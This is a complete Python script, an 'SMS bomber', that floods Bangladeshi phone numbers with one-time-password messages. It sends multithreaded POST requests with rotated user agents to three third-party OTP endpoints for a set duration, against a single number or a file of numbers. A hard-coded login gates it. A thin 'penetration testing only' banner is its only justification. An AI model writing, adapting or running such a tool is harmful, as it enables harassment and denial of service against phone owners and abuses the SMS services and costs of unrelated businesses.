#!/usr/bin/env python3
"""
🇧🇩 BANGLADESH SMS BOMBER PRO v4.0 - ULTIMATE EDITION
=====================================================
Professional Penetration Testing Tool - Multi-Target Support
Author: CyberGuard BD Elite | Version: 4.0
"""

import requests
import threading
import time
import random
import argparse
import json
import re
import os
import sys
import getpass
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime
from colorama import init, Fore, Style, Back
import urllib3
import csv

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
init(autoreset=True)

# ================= LOGIN SYSTEM =================
def login_system():
    os.system('clear' if os.name == 'posix' else 'cls')
    print(f"{Fore.YELLOW + Style.BRIGHT}╔════════════════════════════════════════════╗")
    print(f"║          SECURITY AUTHENTICATION           ║")
    print(f"╚════════════════════════════════════════════╝{Style.RESET_ALL}")
    
    # ইউজারনেম এবং পাসওয়ার্ড সেট করা হয়েছে
    VALID_USER = "masrafi"
    VALID_PASS = "masrafi"
    
    user = input(f"{Fore.CYAN}👤 Username: {Style.RESET_ALL}")
    # পাসওয়ার্ড টাইপ করার সময় স্ক্রিনে দেখা যাবে না (নিরাপত্তার জন্য)
    password = getpass.getpass(f"{Fore.CYAN}🔑 Password: {Style.RESET_ALL}")
    
    if user == VALID_USER and password == VALID_PASS:
        print(f"\n{Fore.GREEN}✅ Access Granted! Loading components...{Style.RESET_ALL}")
        time.sleep(1.5)
        return True
    else:
        print(f"\n{Fore.RED}❌ Access Denied! Incorrect credentials.{Style.RESET_ALL}")
        sys.exit()
# ================================================

class BDSMSBomberUltimate:
    def __init__(self, targets_file=None, single_target=None):
        self.session_pool = {}
        self.stats = {
            'total_sent': 0,
            'errors': 0,
            'targets_completed': 0
        }
        self.lock = threading.Lock()
        self.start_time = time.time()
        
        self.apis = [
            {"name": "QuizGiri", "url": "https://developer.quizgiri.xyz/api/v2.0/send-otp", 
             "data": lambda t: {"phone": t, "country_code": "BD"}},
            {"name": "EonBazar", "url": "https://app.eonbazar.com/api/auth/login", 
             "data": lambda t: {"phone": t, "country_code": "+880"}},
            {"name": "Shikho", "url": "https://api.shikho.com/auth/v2/send/sms", 
             "data": lambda t: {"phone": t, "type": "otp"}},
        ]
        
        self.targets = self.load_targets(targets_file, single_target)
    
    def load_targets(self, file_path, single_target):
        targets = []
        if single_target:
            targets.append(self.format_bd_number(single_target))
        elif file_path and os.path.exists(file_path):
            with open(file_path, 'r') as f:
                for line in f:
                    num = line.strip()
                    if num and self.is_valid_bd_number(num):
                        targets.append(self.format_bd_number(num))
        return targets
    
    def format_bd_number(self, number):
        number = re.sub(r'[^\d+]', '', number)
        if number.startswith('880'): number = number[3:]
        elif number.startswith('0'): number = number[1:]
        elif number.startswith('+880'): number = number[4:]
        elif number.startswith('+'): number = number[1:]
        if len(number) == 10 and number.startswith(('13','15','16','17','18','19')):
            return number
        return f"01{number.zfill(9)}"
    
    def is_valid_bd_number(self, number):
        formatted = self.format_bd_number(number)
        return bool(re.match(r'^01[3-9]\d{8}$', formatted))
    
    def get_session(self):
        session_id = threading.current_thread().ident
        if session_id not in self.session_pool:
            session = requests.Session()
            ua_list = [
                'Mozilla/5.0 (Linux; Android 13; SM-G998B) AppleWebKit/537.36',
                'Mozilla/5.0 (Linux; Android 12; RMX3360) AppleWebKit/537.36',
                'Mozilla/5.0 (Linux; Android 11; SM-G973F) AppleWebKit/537.36'
            ]
            session.headers.update({
                'User-Agent': random.choice(ua_list),
                'Content-Type': 'application/json',
                'Accept': 'application/json'
            })
            self.session_pool[session_id] = session
        return self.session_pool[session_id]
    
    def send_sms(self, target, api):
        try:
            session = self.get_session()
            data = api["data"](target)
            response = session.post(api["url"], json=data, timeout=12, verify=False)
            if response.status_code in [200, 201, 202, 422]:
                with self.lock:
                    self.stats['total_sent'] += 1
                return True
            return False
        except:
            with self.lock:
                self.stats['errors'] += 1
            return False
    
    def attack_target(self, target, duration=120):
        start = time.time()
        with ThreadPoolExecutor(max_workers=40) as executor:
            while time.time() - start < duration:
                futures = []
                for api in random.sample(self.apis, k=random.randint(2, 3)):
                    future = executor.submit(self.send_sms, target, api)
                    futures.append(future)
                time.sleep(random.uniform(0.2, 0.6))
        with self.lock:
            self.stats['targets_completed'] += 1
        return f"{Fore.GREEN}✅ {target} - Completed ({self.stats['total_sent']} SMS){Style.RESET_ALL}"

def ultimate_banner():
    print(f"{Fore.RED + Back.WHITE + Style.BRIGHT}")
    print("""
    ╔══════════════════════════════════════════════════════════════════════════════╗
    ║  🇧🇩 BANGLADESH SMS BOMBER PRO v4.0 - ULTIMATE EDITION                      ║
    ║  ========================================================================= ║
    ║  🔹 Multi-Target Support (File + Single)                                   ║
    ║  ⚠️  PROFESSIONAL PENETRATION TESTING ONLY!                               ║
    ╚══════════════════════════════════════════════════════════════════════════════╝
    """)
    print(f"{Style.RESET_ALL}")

def print_live_dashboard(stats, targets):
    elapsed = time.time() - stats['start_time']
    rate = stats['total_sent'] / elapsed if elapsed > 0 else 0
    os.system('clear' if os.name == 'posix' else 'cls')
    ultimate_banner()
    print(f"{Fore.CYAN + Style.BRIGHT}{'═' * 85}{Style.RESET_ALL}")
    print(f"🎯 Targets: {len(targets):>3} | 📱 Sent: {stats['total_sent']:>4} | ⚡ Rate: {rate:.1f} SMS/s")
    print(f"{Fore.CYAN + Style.BRIGHT}{'═' * 85}{Style.RESET_ALL}")

def main():
    # প্রথমেই লগইন সিস্টেম কল করা হলো
    login_system()
    
    parser = argparse.ArgumentParser(description="🇧🇩 Bangladesh SMS Bomber Pro v4.0")
    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument("-t", "--target", help="Single target number")
    group.add_argument("-f", "--file", help="File containing targets")
    parser.add_argument("--threads", "-T", type=int, default=40)
    parser.add_argument("--duration", "-d", type=int, default=120)
    args = parser.parse_args()
    
    bomber = BDSMSBomberUltimate(args.file, args.target)
    if not bomber.targets:
        print(f"{Fore.RED}❌ No valid targets found!{Style.RESET_ALL}")
        return
    
    bomber.stats['start_time'] = time.time()
    try:
        with ThreadPoolExecutor(max_workers=args.threads) as executor:
            futures = [executor.submit(bomber.attack_target, target, args.duration) for target in bomber.targets]
            while not all(f.done() for f in futures):
                print_live_dashboard(bomber.stats, bomber.targets)
                time.sleep(2)
        print(f"\n{Fore.GREEN}🎉 ATTACK COMPLETED SUCCESSFULLY!{Style.RESET_ALL}")
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}⛔ Stopped by user{Style.RESET_ALL}")

if __name__ == "__main__":
    main()
